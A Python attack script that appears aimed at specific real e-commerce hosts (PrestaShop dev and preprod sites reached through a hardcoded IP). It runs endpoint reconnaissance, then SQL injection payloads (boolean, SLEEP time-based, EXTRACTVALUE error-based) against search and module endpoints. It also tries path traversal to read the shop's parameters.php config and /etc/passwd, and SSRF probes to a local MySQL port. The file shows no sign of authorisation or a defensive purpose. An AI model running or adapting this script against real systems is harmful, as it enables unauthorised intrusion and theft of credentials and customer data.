#!/usr/bin/env python3
import sys, json, time, ssl, socket, re, os

IP = '57.128.124.17'
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'
ERRMARK = re.compile(r'(SQLSTATE|You have an error|mysqli|SQL syntax|Warning: |Fatal error|Uncaught|Stack trace|Doctrine|PDOException|syntax error|prestashop|Duplicate entry|Table .* doesn.t exist|XPATH)', re.I)

def http(host, method, path, body=None, hdrs=None, timeout=20, sni=None):
    sni = sni or host
    t0 = time.time()
    data = body.encode() if isinstance(body, str) else (body or b'')
    h = {'Host': host, 'User-Agent': UA, 'Accept': 'text/html,application/json,*/*',
         'Accept-Encoding': 'identity', 'Connection': 'close'}
    if body is not None:
        h['Content-Type'] = hdrs.pop('Content-Type') if hdrs and 'Content-Type' in hdrs else 'application/x-www-form-urlencoded'
        h['Content-Length'] = str(len(data))
    for k, v in (hdrs or {}).items():
        h[k] = v
    req = '%s %s HTTP/1.1\r\n' % (method, path) + ''.join('%s: %s\r\n' % (k, v) for k, v in h.items()) + '\r\n'
    code = -1; loc = ''; txt = ''; err = ''
    try:
        sock = socket.create_connection((IP, 443), timeout=timeout)
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        ctx.set_alpn_protocols(['http/1.1'])
        s = ctx.wrap_socket(sock, server_hostname=sni)
        s.sendall(req.encode() + data)
        buf = b''
        while True:
            ch = s.recv(65536)
            if not ch: break
            buf += ch
            if len(buf) > 3000000: break
        s.close()
        head, _, rest = buf.partition(b'\r\n\r\n')
        lines = head.decode('latin-1').split('\r\n')
        m = re.match(r'HTTP/\d\.\d (\d+)', lines[0] if lines else '')
        code = int(m.group(1)) if m else -1
        for ln in lines[1:]:
            if ln.lower().startswith('location:'):
                loc = ln.split(':', 1)[1].strip()
        if re.search(r'^transfer-encoding:\s*chunked', head.decode('latin-1'), re.M | re.I):
            out = b''; p = rest
            while True:
                i = p.find(b'\r\n')
                if i < 0: break
                try: n = int(p[:i].split(b';')[0], 16)
                except: break
                if n == 0: break
                out += p[i + 2:i + 2 + n]; p = p[i + 2 + n + 2:]
            rest = out
        txt = rest.decode('utf-8', 'replace')
    except Exception as e:
        err = str(e)[:90]
    el = time.time() - t0
    marks = sorted(set(mm.group(0)[:30] for mm in ERRMARK.finditer(txt)))[:6]
    title = (re.search(r'<title[^>]*>(.*?)</title>', txt, re.S | re.I).group(1).strip()[:70] if '<title' in txt.lower() else '')
    print(json.dumps({'h': host, 'm': method, 'p': path[:150], 'code': code, 'len': len(txt),
                      'sec': round(el, 2), 'loc': loc[:100], 'title': title, 'marks': marks, 'err': err}))
    return code, txt, el

MODE = sys.argv[1] if len(sys.argv) > 1 else 'recon'
HOSTS = os.environ.get('HOSTS', 'dev.subsonic.com,preprod.subsonic.com').split(',')

RECON = [
  '/fr/', '/fr/recherche?controller=search&s=gaming', '/fr/7-chaises-gaming',
  '/index.php?controller=search&s=gaming', '/index.php?controller=pdf-invoice&id_order=1',
  '/download-file.php?filename=test.txt',
  '/module/productcomments/CommentGrade?id_products[]=890',
  '/modules/paypal/express_checkout/ajax.php?get_qty=1&id_product=171',
  '/module/lgconsultas/responses', '/fr/module/lgconsultas/responses',
  '/modules/leocustomajax/leoajax.php?rand=1',
  '/modules/sendtoafriend/sendtoafriend_ajax.php',
  '/module/psgdpr/FrontAjaxGdpr',
  '/modules/creativeelements/ajax',
  '/module/phcompatlogos/render?ajax=1&ids=890',
  '/module/cdc_googletagmanager/async?action=user',
  '/fr/inscription', '/fr/nous-contacter', '/fr/panier',
]

if MODE == 'recon':
    for host in HOSTS:
        print('#####', host)
        for p in RECON:
            http(host, 'GET', p)
elif MODE == 'sql':
    PAY = ['gaming', "gaming'", "gaming' AND '1'='1", "gaming' AND '1'='2",
           "gaming' AND SLEEP(4)-- -", "gaming' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))-- -"]
    SINKS = ['/fr/recherche?controller=search&s=', '/index.php?controller=search&s=',
             '/fr/recherche?s=', '/fr/7-chaises-gaming?%71=']
    for host in HOSTS:
        for sk in SINKS:
            print('### sink', host, sk)
            for p in PAY:
                from urllib.parse import quote
                http(host, 'GET', sk + quote(p, safe=''))
elif MODE == 'mod':
    for host in HOSTS:
        print('#####', host)
        # ajax POST bodies
        tests = [
          ('POST', '/modules/creativeelements/ajax', 'action=get_widgets'),
          ('POST', '/modules/creativeelements/ajax', 'action=get_template&template_id=1'),
          ('POST', '/module/psgdpr/FrontAjaxGdpr', 'action=getData&id_customer=1'),
          ('POST', '/modules/sendtoafriend/sendtoafriend_ajax.php', 'id_product=1'),
          ('POST', '/modules/eicaptcha/eicaptcha-ajax.php', 'action=check'),
          ('GET', '/fr/module/lgconsultas/responses?id=1', None),
          ('GET', "/fr/module/lgconsultas/responses?id=1'", None),
          ('GET', '/module/productcomments/CommentGrade?id_products[]=890', None),
          ('GET', "/module/productcomments/CommentGrade?id_products[]=890'", None),
          ('GET', "/module/productcomments/CommentGrade?id_products[]=890' AND '1'='2", None),
          ('GET', '/modules/paypal/express_checkout/ajax.php?get_qty=1&id_product=171', None),
          ('GET', "/modules/paypal/express_checkout/ajax.php?get_qty=1&id_product=171'", None),
          ('GET', '/modules/sendtoafriend/sendtoafriend_ajax.php?id_product=1', None),
          ('GET', '/module/phcompatlogos/render?ajax=1&ids=890', None),
          ('GET', "/module/phcompatlogos/render?ajax=1&ids=890'", None),
        ]
        for m, p, b in tests:
            http(host, m, p, b)
        # traversal / LFI
        for p in ['/download-file.php?filename=../../app/config/parameters.php',
                  '/download-file.php?filename=../../../../etc/passwd',
                  '/download-file.php?filename=/etc/passwd',
                  '/download-file.php?filename=../../var/cache/prod/appParameters.php',
                  '/download-file.php?filename=....//....//app/config/parameters.php',
                  '/index.php?controller=download-file&filename=../../app/config/parameters.php',
                  '/download-file.php?id_product=1&filename=../../app/config/parameters.php']:
            http(host, 'GET', p)
        # upload / contact form recon (look for customization/upload fields)
        code, t, _ = http(host, 'GET', '/fr/7-chaises-gaming')
        for kw in ['customization', 'upload', 'file', 'name="contact']:
            print(json.dumps({'kw': kw, 'n': t.lower().count(kw)}))
elif MODE == 'ssrf':
    for host in HOSTS:
        for p in ['/modules/mondialrelay/ajax.php?url=http://127.0.0.1:3306/',
                  '/module/mondialrelay/ajax?url=http://127.0.0.1:3306/',
                  '/modules/upsell/ajax.php?url=http://127.0.0.1:3306/',
                  '/fr/module/blockwishlist/mywishlist']:
            http(host, 'GET', p)
print('=== END', MODE, '===')
